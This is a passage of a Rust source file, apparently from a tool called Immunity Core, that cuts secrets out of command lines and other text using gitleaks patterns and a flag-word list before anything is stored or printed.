//! Secrets cut out of what the core keeps and prints.
//!
//! A command line can hold a token or a password, and what the core keeps and prints reaches the
//! person's agent, which may be a model in the cloud. The published rules are evaluated on the
//! event as the log holds it, in memory, before anything here runs, so no rule ever sees a cut.
//! The cut is made where an event becomes stored evidence (`events::keep`) and again where stored
//! evidence or an event is printed (`finding_answer`, `matches::event`), so a newer set
//! applies to rows kept before it. Prose is cut and never refused: what the collector printed
//! (`said`), the reasons a person or their agent gives (`findings::answer`, `owner::say`) and a
//! verdict's reason. A value that is a key, such as a verdict's case, is refused when it holds a
//! secret (`holds`, `verdict_command.rs`) and never rewritten. A failure cuts what it repeats where it is
//! printed (`command_output::fail`).
//!
//! Two things a source quotes from the core's output are exempt, read once, in `cut_with`, for
//! every kind of text (`Piece::Quoted`): a mark of a kind the set cuts, bare or with its
//! backslash doubled as JSON writes it, and a kind written out where the core prints it in a
//! list of cuts (`"kind":"<kind>"`). An exemption covers only its own bytes and never changes how
//! any other byte is read: the patterns read the line with it as a boundary and with it gone,
//! and take the cuts of both; a value that begins with a mark ends where a real value would.
//! Only a value that is nothing but the mark, with the quotes and closers that end its word, is
//! not cut. An exemption is kept and shown as text, so it never reads back as the core's.
//!
//! What a secret is, is not ours to say. The patterns are gitleaks's, shipped as data in
//! `rules/secrets/gitleaks/`, evaluated with gitleaks's semantics as its `detect/detect.go`
//! defines them: a keyword gate over the lowercased text, the regular expression, the secret
//! group, the entropy threshold, and the regular expressions and stopwords of the global
//! allowlist and the rule's. Its regular expressions are RE2's; `regex::bytes` with Unicode off
//! has RE2's ASCII meaning of `\w`, `\d`, `\s` and `\b`. Not taken: the `gitleaks:allow`
//! comment, with which any command line could switch the cut off, the decoding passes, and the
//! path allowlists. gitleaks was written for files and misses the forms a command line takes, so
//! `rules/secrets/command-line.json` adds, as data, a word list for flags whose value is a secret
//! (Datadog's, and three words of Immunity Core's own) and three patterns. Matching a word against a
//! name is Immunity Core's own code: `-`, `_` and `.` read alike, a name taken at every `=`, `:`, `&` or
//! `?` in a word, its value after `=` or `:`, or as the next word or argument unless that is
//! a flag. Names and values come from one reading of shell words (`Words`), and where a
//! value ends is decided in one place, `Words::value_end`, for every form of the core's own:
//! what the reading does not follow exactly runs to the end of the argument.
//!
//! Only the secret is replaced, never what is around it: a cut stays inside one argument, and the
//! arguments keep their count. The mark, `\cut{<kind> <length>}`, names the kind (the set and the
//! pattern) and the length in characters. In the contract a backslash from the source is written
//! `\u{5c}`, so a bare one begins a mark no source can forge, and every printed event also lists
//! its cuts. In the store a source's backslash is written the same way, so a mark read back is
//! always the core's own; text from a source (`Text::source`) never yields one. `Kept` lists
//! the kinds of kept text that may hold a secret and are read back as text, and every reader of
//! such text goes by it.
//!
//! If the set does not load whole (its sum differs, a key this build does not read, a self-test
//! on planted fakes that is not cut), nothing is printed or kept raw: every argument is withheld
//! whole. A pattern is compiled the first time a line holds one of its keywords; one that does
//! not compile withholds whole every line it would read, and the tests compile every pattern
//! shipped. A line longer than `LINE_CAP` is withheld whole too, with a mark of its own.
//!
//! Text from a source reaches output one way, `said` (or `Text::said`), on every surface: the
//! contract, the text for a person, the pages and `immunity watch`. It cuts the text and writes a
//! source's backslash `\u{5c}`, so no source can write a mark, and a cap on length is taken
//! after the cut and never breaks a mark. It is cut where it is put beside the core's words,
//! piece by piece (`Text::then`): a line the core composed is never cut as a whole, so what one
//! source said cannot take the core's words with it, and a text withheld whole is one mark in
//! its own place. Decisions are made from the text as the source said it.
//!
//! The core never validates a secret: nothing here sends anything anywhere.

use aho_corasick::AhoCorasick;
use regex::bytes::{Regex, RegexBuilder};
use serde_json::Value;
use std::collections::BTreeSet;
use std::sync::OnceLock;

const GITLEAKS: &str = include_str!("../rules/secrets/gitleaks/gitleaks.json");
/// The sha256 of both files of the set, checked each time it loads.
const SUMS: &str = include_str!("../rules/secrets/SHA256SUMS");
const COMMAND_LINE: &str = include_str!("../rules/secrets/command-line.json");

/// The most bytes of one text, an event's arguments joined by spaces, that are searched. A longer
/// one is withheld whole. Each regular expression is linear and the stopwords are one automaton,
/// but gitleaks's generic rule checks an allowlist against the whole line for every match, so a
/// line with no newline packed with matches costs the square of its length. Measured on such an
/// invented line in a release build, on a loaded machine: 64 KiB took 29 ms, 256 KiB 0.8 s and
/// 1 MiB, `ARG_MAX`, 6.9 s. Packed matches each on a short line of their own took 8 ms at
/// 64 KiB, and ordinary text of 1 MiB under 10 ms.
pub const LINE_CAP: usize = 64 << 10;
/// The kinds of a cut that are not a pattern's: a text over `LINE_CAP`, and a set that did not
/// load.
pub const TOO_LONG: &str = "immunity:too-long";
pub const NO_PATTERNS: &str = "immunity:no-patterns";
/// The kind of a value cut because its flag's name is one of the words.
pub const FLAG_VALUE: &str = "immunity:flag-value";

/// One cut, as an answer lists it: which argument, the kind, and how many characters were cut.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Cut {
    pub argument: usize,
    pub kind: String,
    pub length: usize,
}

/// A text as pieces: what is shown, what was cut, and a mark a source wrote.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Piece {
    Text(String),
    Cut {
        kind: String,
        length: usize,
    },
    /// A well-formed mark of a kind the set cuts, written by a source that quoted the core's
    /// output (bare, or with its backslash doubled as JSON writes it): a value already cut. It is
    /// text, kept and shown as text, so it never reads back as a mark the core made.
    Quoted(String),
}

/// How a mark is written. Its kind is a set's name and a pattern's id, which hold no backslash,
/// brace or space.
pub fn mark(kind: &str, length: usize) -> String {
    format!("\\cut{{{kind} {length}}}")
}

/// An event's arguments, cut.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Args(pub Vec<Vec<Piece>>);

impl Args {
    /// Arguments as the log holds them, cut.
    pub fn raw(args: &[String]) -> Args {
        raw_in(set().ok(), args)
    }

    /// Arguments as the store holds them, cut again: a set newer than the one that cut them
    /// applies to what is shown.
    pub fn stored(args: &[String]) -> Args {
        Args(cut_with(
            set().ok(),
            args.iter().map(|a| parse(a)).collect(),
        ))
    }

    /// The arguments as the store keeps them.
    pub fn store(&self) -> Vec<String> {
        self.shown(store_escape)
    }

    /// The arguments shown: each piece of text through `esc`, each mark as it is.
    pub fn shown(&self, esc: impl Fn(&str) -> String) -> Vec<String> {
        self.0.iter().map(|a| show(a, &esc)).collect()
    }

    /// Every cut, in order.
    pub fn cuts(&self) -> Vec<Cut> {
        let mut out = Vec::new();
        for (argument, pieces) in self.0.iter().enumerate() {
            for p in pieces {
                if let Piece::Cut { kind, length } = p {
                    out.push(Cut {
                        argument,
                        kind: kind.clone(),
                        length: *length,
                    });
                }
            }
        }
        out
    }
}

fn raw_in(set: Option<&Set>, args: &[String]) -> Args {
    Args(cut_with(set, args.iter().map(|a| text_pieces(a)).collect()))
}

/// One text, cut: what a source wrote, such as the collector's last line or a verdict's reason.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Text(pub Vec<Piece>);

impl Text {
    /// Text as a source wrote it, cut. Nothing in it is read as a mark: a source cannot write one.
    pub fn source(s: &str) -> Text {
        Text(cut_one(set().ok(), text_pieces(s)))
    }

    /// The text as the store keeps it: a source's backslash written `\u{5c}`, marks bare.
    pub fn store(&self) -> String {
        show(&self.0, &store_escape)
    }

    /// The core's own words or a name, such as a path, to be put beside a source's text: never
    /// cut, and shown as `said` shows any text, a backslash as `\u{5c}`.
    pub fn ours(s: &str) -> Text {
        Text(text_pieces(s))
    }

    /// The text as every output shows it, the contract, the text for a person, the pages and
    /// `immunity watch` alike: each mark bare, and in a source's text a backslash and every hidden
    /// character written `\u{…}`, so no text from a source can read as a mark.
    pub fn said(&self) -> String {
        self.said_within(usize::MAX)
    }

    /// `said`, at most `cap` characters: past it, what fits and `…`. A mark and a character
    /// written `\u{…}` are whole or left out, never broken.
    pub fn said_within(&self, cap: usize) -> String {
        let (mut whole, mut count) = (String::new(), 0);
        units(&self.0, |u| {
            whole.push_str(u);
            count += u.chars().count();
            true
        });
        if count <= cap {
            return whole;
        }
        let (mut out, mut room) = (String::new(), cap.saturating_sub(1));
        units(&self.0, |u| {
            let n = u.chars().count();
            let fits = n <= room;
            if fits {
                out.push_str(u);
                room -= n;
            }
            fits
        });
        // No room even for `…` when the cap is nothing.
        if cap > 0 {
            out.push('…');
        }
        out
    }

    /// What was cut out of it, each piece by its kind and length, so a caller knows what was
    /// kept of what it gave.
    pub fn cuts(&self) -> Vec<(&str, usize)> {
        self.0
            .iter()
            .filter_map(|p| match p {
                Piece::Cut { kind, length } => Some((kind.as_str(), *length)),
                Piece::Text(_) | Piece::Quoted(_) => None,
            })
            .collect()
    }
}

/// What was cut out of a text of one piece, a reason, as the contract lists it: `argument` 0,
/// each piece by its kind and length, in order.
pub fn reason_cuts(t: &Text) -> Vec<crate::contract::v1::Cut> {
    t.cuts()
        .into_iter()
        .map(|(kind, length)| crate::contract::v1::Cut {
            argument: 0,
            kind: kind.to_string(),
            length: length as u64,
        })
        .collect()
}

/// A reference that came from outside the core: a path, a package, a lockfile's key, an entity's
/// id, a disk's name, a rule's title. Whole: never cut, as the contract gives a reference. It has
/// no `Display` and gives up no `&str`, so it reaches the text for a person only through the
/// printer, `quoted` in a sentence or a list and `bare` alone beside a label or in a cell, and a
/// page only through `html`, or `attr` inside an attribute's quotes.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Name(String);

/// Prose a source wrote: a system error's message, a tool's line, a person's or an agent's
/// reason. Cut, and printed as a name is.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Said(Text);

impl Name {
    /// A name as a contract's `_text` field holds it, escaped one to one (`escaped::whole`).
    pub fn given(text: &str) -> Name {
        Name(crate::contract::unescape(text))
    }

    /// A name as the Mac gave it, such as a place made of an id a contract's field gave.
    pub fn of(raw: &str) -> Name {
        Name(raw.to_string())
    }

    fn shown(&self) -> String {
        crate::contract::escape(&self.0, crate::icu::hidden)
    }

    /// In a sentence or a list: in double quotes (`quoted`).
    pub fn quoted(&self) -> String {
        quoted(&self.shown())
    }

    /// Alone beside a label or in a cell (`bare`).
    pub fn bare(&self) -> String {
        bare(self.shown())
    }

    /// On a page (`html`).
    pub fn html(&self) -> String {
        html(&self.shown())
    }

    /// On a page where a path or an identifier is set in a narrow column: `html`, cut into parts
    /// after each `/`, `#`, `@` and `:`, which a line may break between. A browser breaks after a
    /// `/` before a letter by itself (UAX #14, a symbol that allows a break after), so a point to
    /// break, `<wbr>`, is put only between other parts. A part that holds anything but ASCII
    /// letters, digits, `.`, `_` and `~`, such as a hyphen or a space a browser would break a
    /// line at, is in an element of its own, `<span class="sg">`, which the stylesheet keeps whole
    /// on a line where it fits. A line so breaks inside a part only where the part alone is wider
    /// than the line. The parts are cut before they are escaped, so none is cut inside an entity,
    /// and the text keeps every character.
    pub fn html_path(&self) -> String {
        let shown = self.shown();
        let whole = |c: char| c.is_ascii_alphanumeric() || "._~/#@:".contains(c);
        let mut out = String::from("<bdi class=\"src\">");
        let mut after: Option<char> = None;
        for p in shown.split_inclusive(['/', '#', '@', ':']) {
            let letter = p.starts_with(|c: char| c.is_ascii_alphabetic());
            if after.is_some_and(|s| s != '/' || !letter) {
                out.push_str("<wbr>");
            }
            match p.chars().all(whole) {
                true => out.push_str(&crate::escaped::esc(p)),
                false => out.push_str(&format!(
                    "<span class=\"sg\">{}</span>",
                    crate::escaped::esc(p)
                )),
            }
            after = p.chars().last();
        }
        out.push_str("</bdi>");
        out
    }

    /// Inside an attribute's double quotes on a page: the entities of its shown form.
    pub fn attr(&self) -> String {
        crate::escaped::esc(&self.shown())
    }
}

impl Said {
    /// What a source said, cut.
    pub fn of(raw: &str) -> Said {
        Said(Text::source(raw))
    }

    /// What a source said as a contract's `_text` field holds it, already cut (`said`): its
    /// marks are read back as marks and nothing is cut again.
    pub fn given(text: &str) -> Said {
        Said(Text(parse(text)))
    }

    pub fn quoted(&self) -> String {
        quoted(&self.0.said())
    }

    pub fn bare(&self) -> String {
        bare(self.0.said())
    }

    pub fn html(&self) -> String {
        html(&self.0.said())
    }
}

/// Text from outside in a sentence of the core's or in a list, already escaped one to one: in
/// double quotes, a quote inside written `\"`. A backslash is `\u{5c}` and a line break `\u{a}`
/// already, so nothing inside can close the quotation or end the line, and the core's own
/// words never hold a double quote.
fn quoted(shown: &str) -> String {
    format!("\"{}\"", shown.replace('"', "\\\""))
}

/// Text from outside alone in its place, already escaped one to one, with a space at either end
/// written `\u{20}`, so what is there is seen whole.
fn bare(mut shown: String) -> String {
    if shown.ends_with(' ') {
        shown.pop();
        shown.push_str("\\u{20}");
    }
    if shown.starts_with(' ') {
        shown.replace_range(..1, "\\u{20}");
    }
    shown
}

/// Text from outside on a page, already escaped one to one: the entities of it in an element of
/// its own, `<bdi class="src">`, so a tag in it is shown as text and right-to-left letters in it
/// never reorder the core's words around it. The core's own words are never inside one.
fn html(shown: &str) -> String {
    format!("<bdi class=\"src\">{}</bdi>", crate::escaped::esc(shown))
}

/// Names and what their sources said, already printed for a sentence (`quoted`), such as the
/// part of a fault line the terminal sets after the core's words, on a page: in one element of
/// its own, as `html` sets one name.
pub fn quoted_html(quoted: &str) -> String {
    html(quoted)
}

/// One text cut by `set`, or withheld whole without one.
fn cut_one(set: Option<&Set>, text: Vec<Piece>) -> Vec<Piece> {
    cut_with(set, vec![text]).pop().unwrap_or_default()
}

/// What a source said, as every output shows it: the one way such text reaches output.
pub fn said(s: &str) -> String {
    Text::source(s).said()
}

/// `said`, at most `cap` characters (`Text::said_within`).
pub fn said_within(s: &str, cap: usize) -> String {
    Text::source(s).said_within(cap)
}

/// The kinds of text the store keeps, beside the arguments of evidence (`Args::stored`), that
/// may hold a secret and are read back as text: the last line the collector printed, a verdict's
/// reason and case, and the reason of a person's answer to a finding, of a statement about a
/// machine, and of a reset. Each is kept cut, in the store's form, and its readers read it
/// through `Kept::read`, cut again.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kept {
    Said,
    Reason,
    Case,
    AnswerReason,
    OwnerReason,
    ResetReason,
}

impl Kept {
    /// One text of this kind as the store keeps it, read cut: marks are read only in the store's
    /// own form, and a set newer than the one that kept it applies.
    pub fn read(self, s: &str) -> Text {
        Text(cut_one(set().ok(), parse(s)))
    }
}

/// The fields of a verdict's journal entry that hold the response layer's text.
pub const VERDICT_ENTRY_TEXT: [&str; 2] = ["reason", "case"];

/// Whether a text holds a secret the set recognises: whether cutting it, as a source's text is
/// cut, cuts anything. Asked only of a value that is a key, which is refused rather than
/// rewritten. `Err` when the set did not load, so a caller refuses rather than takes the text as
/// clean.
pub fn holds(s: &str) -> Result<bool, &'static str> {
    holds_in(set(), s)
}

fn holds_in(set: Result<&Set, &str>, s: &str) -> Result<bool, &'static str> {
    let set = set.map_err(|_| "the patterns secrets are recognised by did not load")?;
    Ok(cut_one(Some(set), text_pieces(s))
        .iter()
        .any(|p| matches!(p, Piece::Cut { .. })))
}

fn store_escape(s: &str) -> String {
    crate::contract::escape(s, |_| false)
}

fn show(pieces: &[Piece], esc: &impl Fn(&str) -> String) -> String {
    pieces
        .iter()
        .map(|p| match p {
            Piece::Text(t) | Piece::Quoted(t) => esc(t),
            Piece::Cut { kind, length } => mark(kind, *length),
        })
        .collect()
}

/// The text as `Text::said` writes it, unit by unit, to `take` until it says stop: a mark, or
/// one character of a source's text, a backslash or a hidden one as `\u{…}`.
fn units(pieces: &[Piece], mut take: impl FnMut(&str) -> bool) {
    let mut unit = String::new();
    for p in pieces {
        match p {
            Piece::Text(t) | Piece::Quoted(t) => {
                for c in t.chars() {
                    unit.clear();
                    if c == '\\' || crate::icu::hidden(c) {
                        unit.extend(c.escape_unicode());
                    } else {
                        unit.push(c);
                    }
                    if !take(&unit) {
                        return;
                    }
                }
            }
            Piece::Cut { kind, length } => {
                if !take(&mark(kind, *length)) {
                    return;
                }
            }
        }
    }
}

fn text_pieces(s: &str) -> Vec<Piece> {
    if s.is_empty() {
        Vec::new()
    } else {
        vec![Piece::Text(s.to_string())]
    }
}

/// The pieces of a text in the store's form: each mark is the core's, and the text between is
/// unescaped. A mark a source wrote is kept escaped, so it is text here, and the cutting reads it
/// again as a mark quoted (`Set::quoted`).
fn parse(s: &str) -> Vec<Piece> {
    let mut out = Vec::new();
    let mut at = 0;
    for (start, end, kind, length) in marks(s) {
        if start > at {
            out.push(Piece::Text(crate::contract::unescape(&s[at..start])));
        }
        out.push(Piece::Cut { kind, length });
        at = end;
    }
    if at < s.len() {
        out.push(Piece::Text(crate::contract::unescape(&s[at..])));
    }
    out
}

/// Each well-formed mark in `s`, bare: where it begins and ends, its kind and its length. A kind
/// holds only what a set's name and a pattern's id hold, and a length only digits. Linear in the
/// length of `s`: reading a mark stops at the first byte a mark cannot hold, and the backslash
/// that begins the next one is such a byte.
pub(crate) fn marks(s: &str) -> Vec<(usize, usize, String, usize)> {
    let bytes = s.as_bytes();
    let run = |from: usize, ok: fn(u8) -> bool| {
        from + bytes[from..].iter().take_while(|b| ok(**b)).count()
    };
    let mut out = Vec::new();
    let mut from = 0;
    while let Some(at) = s[from..].find("\\cut{").map(|i| from + i) {
        let after = at + 5;
        let kind_end = run(after, |b| {
            b.is_ascii_lowercase() || b.is_ascii_digit() || b":._-".contains(&b)
        });
        let digits = kind_end + 1;
        let length_end = run(digits.min(s.len()), |b| b.is_ascii_digit());
        let parsed = (kind_end > after
            && bytes.get(kind_end) == Some(&b' ')
            && bytes.get(length_end) == Some(&b'}'))
        .then(|| s[digits..length_end].parse::<usize>().ok())
        .flatten();
        // A mark holds no other, so the search goes on after its start either way.
        if let Some(length) = parsed {
            out.push((at, length_end + 1, s[after..kind_end].to_string(), length));
        }
        from = after;
    }
    out
}

/// A piece of text in the joined line: where it is, and which argument and piece it came from.
struct Placed {
    start: usize,
    end: usize,
    argument: usize,
    piece: usize,
}

/// The arguments cut by `set`, every mark kept as it is; with no set, every piece of text is
/// withheld whole. A mark a source wrote is read here, once, for every kind of text: a value
/// already cut (`Set::quoted`).
fn cut_with(set: Option<&Set>, args: Vec<Vec<Piece>>) -> Vec<Vec<Piece>> {
    cut_exempting(set, args, true)
}

/// `cut_with`, with the exemptions read (`exempt`) or not. Without them every piece of text is
/// read as text, so a text that holds no exemption is cut the same either way.
fn cut_exempting(set: Option<&Set>, args: Vec<Vec<Piece>>, exempt: bool) -> Vec<Vec<Piece>> {
    let whole = |args: &[Vec<Piece>], kind: &str| -> Vec<Vec<Piece>> {
        args.iter()
            .map(|pieces| {
                pieces
                    .iter()
                    .map(|p| match p {
                        Piece::Text(t) | Piece::Quoted(t) => Piece::Cut {
                            kind: kind.to_string(),
                            length: t.chars().count(),
                        },
                        cut => cut.clone(),
                    })
                    .collect()
            })
            .collect()
    };
    let Some(set) = set else {
        return whole(&args, NO_PATTERNS);
    };
    // The length of the line the patterns would read, known before anything reads it: reading
    // the exemptions keeps every byte where it is. Over the cap nothing is read at all.
    let length: usize = args
        .iter()
        .flatten()
        .map(|p| match p {
            Piece::Text(t) | Piece::Quoted(t) => t.len(),
            Piece::Cut { kind, length } => mark(kind, *length).len(),
        })
        .sum::<usize>()
        + args.len().saturating_sub(1);
    if length > LINE_CAP {
        return whole(&args, TOO_LONG);
    }
    let args: Vec<Vec<Piece>> = args
        .into_iter()
        .map(|pieces| {
            pieces
                .into_iter()
                .flat_map(|p| match p {
                    Piece::Text(t) if exempt => set.quoted(&t),
                    other => vec![other],
                })
                .collect()
        })
        .collect();
    // The line the patterns read: the arguments joined by single spaces, as `CommandLine` is,
    // with each mark written out. A span is cut only where it covers text.
    let mut line = String::with_capacity(length);
    let mut texts: Vec<Placed> = Vec::with_capacity(args.len());
    let mut bounds = Vec::with_capacity(args.len());
    let mut marks = Vec::new();
    for (argument, pieces) in args.iter().enumerate() {
        if argument > 0 {
            line.push(' ');
        }
        let start = line.len();
        for (piece, p) in pieces.iter().enumerate() {
            let at = line.len();
            match p {
                Piece::Text(t) => {
                    texts.push(Placed {
                        start: at,
                        end: at + t.len(),
                        argument,
                        piece,
                    });
                    line.push_str(t);
                }
                Piece::Cut { kind, length } => {
                    line.push_str(&mark(kind, *length));
                    marks.push((at, line.len()));
                }
                Piece::Quoted(t) => {
                    line.push_str(t);
                    marks.push((at, line.len()));
                }
            }
        }
        bounds.push((start, line.len()));
    }
    let words = Words::new(&line, &bounds, &marks);
    // An exemption, a mark or a kind in a list of cuts, covers only its own bytes: the patterns
    // read every other byte as they would with it inert, a boundary and nothing at all, and the
    // cuts of both readings are taken. Its own text is never read.
    // A pattern that does not compile cuts nothing, so a line it would read is withheld whole.
    let mut spans = if marks.is_empty() {
        let Some(found) = set.spans(&line, &words, |i| i, Some(&marks)) else {
            return whole(&args, NO_PATTERNS);
        };
        found
    } else {
        let mut spaced = line.clone().into_bytes();
        let mut gone = String::with_capacity(line.len());
        let mut at = Vec::with_capacity(line.len());
        let mut from = 0;
        for &(s, e) in &marks {
            spaced[s..e].fill(b' ');
            gone.push_str(&line[from..s]);
            at.extend(from..s);
            from = e;
        }
        gone.push_str(&line[from..]);
        at.extend(from..=line.len());
        let spaced = String::from_utf8(spaced).expect("only ASCII bytes were replaced");
        let Some(mut found) = set.spans(&spaced, &words, |i| i, Some(&marks)) else {
            return whole(&args, NO_PATTERNS);
        };
        let Some(without) = set.spans(&gone, &words, |i| at[i], None) else {
            return whole(&args, NO_PATTERNS);
        };
        found.extend(without);
        found
    };
    spans.extend(set.flag_values(&words));
    // A value that is a mark, with only quotes and punctuation around it, is already cut; one
    // with anything else beside it in its word is cut as it is.
    spans.retain(|&(s, e, _)| !already_cut(&line, &marks, s, e));
    if spans.is_empty() {
        return args;
    }
    // Overlapping spans are one cut, of the kind of the one that begins first; of two that begin
    // together, the one found first.
    spans.sort_by_key(|s| s.0);
    let mut merged: Vec<(usize, usize, String)> = Vec::new();
    for (s, e, kind) in spans {
        match merged.last_mut() {
            Some(last) if s < last.1 => last.1 = last.1.max(e),
            _ => merged.push((s, e, kind)),
        }
    }
    // Each span cut out of each piece of text it covers, so a cut never crosses an argument or
    // a mark.
    let mut out = args;
    for t in texts.iter().rev() {
        let mut pieces = Vec::new();
        let mut at = t.start;
        // The spans are apart and in order: those that reach into this piece.
        let first = merged.partition_point(|m| m.1 <= t.start);
        for (s, e, kind) in merged[first..].iter().take_while(|m| m.0 < t.end) {
            let (s, e) = ((*s).max(t.start), (*e).min(t.end));
            if s > at {
                pieces.push(Piece::Text(line[at..s].to_string()));
            }
            pieces.push(Piece::Cut {
                kind: kind.clone(),
                length: line[s..e].chars().count(),
            });
            at = e;
        }
        if at < t.end {
            pieces.push(Piece::Text(line[at..t.end].to_string()));
        }
        out[t.argument].splice(t.piece..=t.piece, pieces);
    }
    out
}

/// Whether the span from `s` to `e` reaches a mark and holds nothing else but quotes and
/// punctuation: nothing in it is left to cut.
fn already_cut(line: &str, marks: &[(usize, usize)], s: usize, e: usize) -> bool {
    let plain = |from: usize, to: usize| {
        line.as_bytes()[from.min(to)..to]
            .iter()
            .all(u8::is_ascii_punctuation)
    };
    let first = marks.partition_point(|m| m.1 <= s);
    let mut at = s;
    let mut any = false;
    for &(ms, me) in marks[first..].iter().take_while(|m| m.0 < e) {
        if !plain(at, ms) {
            return false;
        }
        any = true;
        at = me;
    }
    any && plain(at, e)
}

/// One of gitleaks's allowlists, as far as a command line can meet it: regular expressions and
/// stopwords. Paths and commits never allow here, since a command line has neither.
struct Allow {
    target: Target,
    and: bool,
    regexes: Vec<Regex>,
    /// The stopwords, lowercased, as one automaton: `generic-api-key` has 1,445 of them, and
    /// checked one by one for every match they made a line packed with matches slow.
    stopwords: Option<AhoCorasick>,
    /// It also names paths or commits, which an `AND` allowlist then never meets.
    other: bool,
}

enum Target {
    Secret,
    Match,
    Line,
}

struct Rule {
    kind: String,
    /// The regular expression as the set writes it, compiled the first time a line holds one of
    /// the rule's keywords (`regex`): most lines hold the keywords of few rules, and compiling
    /// all of them was most of the time an answer took to load the set.
    pattern: String,
    re: OnceLock<Option<Regex>>,
    /// Indexes into the gate's keywords; none means the rule always runs.
    keywords: Vec<usize>,
    entropy: f64,
    group: usize,
    allows: Vec<Allow>,
    /// gitleaks's global allowlist applies to gitleaks's rules only.
    gitleaks: bool,
    /// A rule of the core's own that finds what stands before a value: the value begins where
    /// the match ends, and `value_end` says where it ends.
    value_follows: bool,
}

impl Rule {
    /// The rule's regular expression, compiled once; `None` when it does not compile.
    fn regex(&self) -> Option<&Regex> {
        self.re.get_or_init(|| compile(&self.pattern).ok()).as_ref()
    }
}

/// A word for a flag's name, Datadog's form: `*` stands for any run of characters. Words and
/// names are compared lowercased, with `-` and `.` read as `_`. A word without `*` is a whole name
/// or the last `_`-separated part of one, so `token` names `GITHUB_TOKEN` and not
/// `--token-count`.
struct Word(String);

/// A name as it is compared with the words.
fn plain_name(name: &str) -> String {
    name.to_ascii_lowercase().replace(['-', '.'], "_")
}

impl Word {
    fn matches(&self, name: &str) -> bool {
        let mut parts = self.0.split('*');
        let first = parts.next().expect("split yields at least one part");
        let Some(last) = parts.next_back() else {
            return name == self.0 || name.rsplit('_').next() == Some(self.0.as_str());
        };
        if !name.starts_with(first)
            || !name.ends_with(last)
            || name.len() < first.len() + last.len()
        {
            return false;
        }
        let mut rest = &name[first.len()..name.len() - last.len()];
        for part in parts {
            match rest.find(part) {
                Some(at) => rest = &rest[at + part.len()..],
                None => return false,
            }
        }
        true
    }
}

/// The patterns, loaded once.
pub struct Set {
    rules: Vec<Rule>,
    global: Vec<Allow>,
    gate: AhoCorasick,
    words: Vec<Word>,
    /// gitleaks's rules evaluated, and those bound to a file path, which never apply here. The
    /// tests pin both.
    #[allow(dead_code)]
    evaluated: usize,
    #[allow(dead_code)]
    file_bound: usize,
    /// Allowlist regular expressions RE2 takes and `regex` refuses, for a literal brace. Without
    /// them more is cut, never less. The tests pin how many.
    #[allow(dead_code)]
    allowlists_dropped: usize,
}

static SET: OnceLock<Result<Set, String>> = OnceLock::new();

#[cfg(test)]
thread_local! {
    /// Set by `tests::without_patterns`: on this thread the set is taken as not loaded.
    static WITHHELD: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// The set, loaded once per process; `Err` with the reason when it did not load whole.
pub fn set() -> Result<&'static Set, &'static str> {
    #[cfg(test)]
    if WITHHELD.with(std::cell::Cell::get) {
        return Err("withheld by a test");
    }
    SET.get_or_init(|| load(GITLEAKS, SUMS, COMMAND_LINE))
        .as_ref()
        .map_err(String::as_str)
}

/// Runs `f` on this thread as if the set had not loaded.
#[cfg(test)]
pub fn without_patterns<T>(f: impl FnOnce() -> T) -> T {
    WITHHELD.with(|w| w.set(true));
    let out = f();
    WITHHELD.with(|w| w.set(false));
    out
}

fn load(gitleaks: &str, sums: &str, command_line: &str) -> Result<Set, String> {
    for (name, text) in [
        ("gitleaks/gitleaks.json", gitleaks),
        ("command-line.json", command_line),
    ] {
        let sum = crate::sha256::hex(text.as_bytes());
        let recorded = sums
            .lines()
            .find_map(|l| l.strip_suffix(&format!("  {name}")));
        if recorded != Some(sum.as_str()) {
            return Err(format!("{name} differs from SHA256SUMS"));
        }
    }
    let set = Set::of(gitleaks, command_line)?;
    set.self_test()?;
    Ok(set)
}

/// Only these keys are read; a file with another is refused, so nothing in it (a validation
/// that would send a secret over the network, an expression in another language) is ignored
/// silently.
const RULE_KEYS: &[&str] = &[
    "id",
    "description",
    "regex",
    "keywords",
    "entropy",
    "allowlists",
    "path",
    "secretGroup",
];
const ALLOW_KEYS: &[&str] = &[
    "description",
    "regexes",
    "regexTarget",
    "paths",
    "stopwords",
    "condition",
    "commits",
];

fn keys(v: &Value, allowed: &[&str], what: &str) -> Result<(), String> {
    let o = v.as_object().ok_or(format!("{what} is not an object"))?;
    match o.keys().find(|k| !allowed.contains(&k.as_str())) {
        Some(k) => Err(format!("{what} has {k}, which this build does not read")),
        None => Ok(()),
    }
}

fn strings(v: &Value, what: &str) -> Result<Vec<String>, String> {
    match v {
        Value::Null => Ok(Vec::new()),
        Value::Array(a) => a
            .iter()
            .map(|s| s.as_str().map(str::to_string))
            .collect::<Option<_>>()
            .ok_or(format!("{what} is not a list of texts")),
        _ => Err(format!("{what} is not a list of texts")),
    }
}

fn compile(rx: &str) -> Result<Regex, regex::Error> {
    RegexBuilder::new(rx).unicode(false).build()
}

impl Set {
    fn of(gitleaks: &str, command_line: &str) -> Result<Set, String> {
        let g: Value = serde_json::from_str(gitleaks).map_err(|e| format!("gitleaks.json: {e}"))?;
        keys(&g, &["global", "rules"], "gitleaks.json")?;
        let mut keywords: Vec<String> = Vec::new();
        // The gate ignores case, as gitleaks's lowercased prefilter does.
        let mut keyword = |k: String| -> usize {
            match keywords.iter().position(|x| *x == k) {
                Some(i) => i,
                None => {
                    keywords.push(k);
                    keywords.len() - 1
                }
            }
        };
        let mut dropped = 0;
        let mut allow = |v: &Value, what: &str| -> Result<Allow, String> {
            keys(v, ALLOW_KEYS, what)?;
            let target = match v["regexTarget"].as_str() {
                None | Some("secret") => Target::Secret,
                Some("match") => Target::Match,
                Some("line") => Target::Line,
                Some(t) => return Err(format!("{what} has the regexTarget {t}")),
            };
            let and = match v["condition"].as_str() {
                None => false,
                Some(c) if c.eq_ignore_ascii_case("or") => false,
                Some(c) if c.eq_ignore_ascii_case("and") => true,
                Some(c) => return Err(format!("{what} has the condition {c}")),
            };
            let mut regexes = Vec::new();
            for rx in strings(&v["regexes"], what)? {
                match compile(&rx) {
                    Ok(re) => regexes.push(re),
                    Err(_) => dropped += 1,
                }
            }
            let stopwords: Vec<String> = strings(&v["stopwords"], what)?
                .iter()
                .map(|w| w.to_lowercase())
                .collect();
            Ok(Allow {
                target,
                and,
                regexes,
                stopwords: match stopwords.is_empty() {
                    true => None,
                    false => Some(
                        AhoCorasick::new(&stopwords)
